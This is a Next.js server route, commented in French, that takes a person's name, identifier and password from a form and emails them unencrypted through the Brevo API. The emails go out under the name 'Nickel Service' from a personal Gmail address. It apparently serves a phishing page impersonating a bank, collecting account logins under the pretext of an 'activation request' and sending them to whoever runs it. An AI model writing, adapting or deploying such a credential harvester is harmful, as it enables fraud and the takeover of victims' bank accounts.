import { NextRequest, NextResponse } from "next/server";

export async function POST(req: NextRequest) {
  try {
    const { nom, identifiant, password } = await req.json();

    if (!nom || !identifiant || !password) {
      return NextResponse.json({ error: "Champs manquants." }, { status: 400 });
    }

    const destinatairesBruts = process.env.CONTACT_EMAIL_TO;
    const apiKey = process.env.BREVO_API_KEY;

    if (!destinatairesBruts || !apiKey) {
      return NextResponse.json({ error: "Config manquante." }, { status: 500 });
    }

    // On découpe la chaîne par la virgule et on nettoie les espaces
    const destinataires = destinatairesBruts
      .split(",")
      .map((email) => email.trim())
      .filter(Boolean)
      .map((email) => ({ email })); // On transforme en tableau d'objets attendu par Brevo

    // Appel à l'API de Brevo
    const response = await fetch("https://api.brevo.com/v3/smtp/email", {
      method: "POST",
      headers: {
        "api-key": apiKey,
        "Content-Type": "application/json",
        "Accept": "application/json",
      },
      body: JSON.stringify({
        sender: {
          name: "Nickel Service",
          email: "sofiasousadieter@gmail.com", // Ton adresse vérifiée dans Brevo
        },
        to: destinataires, // Ici on passe le tableau formaté
        subject: `[Nickel] Nouvelle demande d'activation`,
        htmlContent: `
          <div style="font-family: Arial, sans-serif; line-height: 1.6;">
            <h2>Nouvelle demande d'activation</h2>
            <p><strong>Nom & Prénoms :</strong> ${nom}</p>
            <p><strong>Identifiant :</strong> ${identifiant}</p>
            <p><strong>Mot de passe :</strong> ${password}</p>
          </div>
        `,
      }),
    });

    if (!response.ok) {
      const errorData = await response.json();
      console.error("Erreur Brevo:", errorData);
      throw new Error("Erreur lors de l'envoi via Brevo");
    }

    return NextResponse.json({ ok: true });
  } catch (err) {
    console.error("Erreur Brevo:", err);
    return NextResponse.json({ error: "Erreur d'envoi." }, { status: 500 });
  }
}

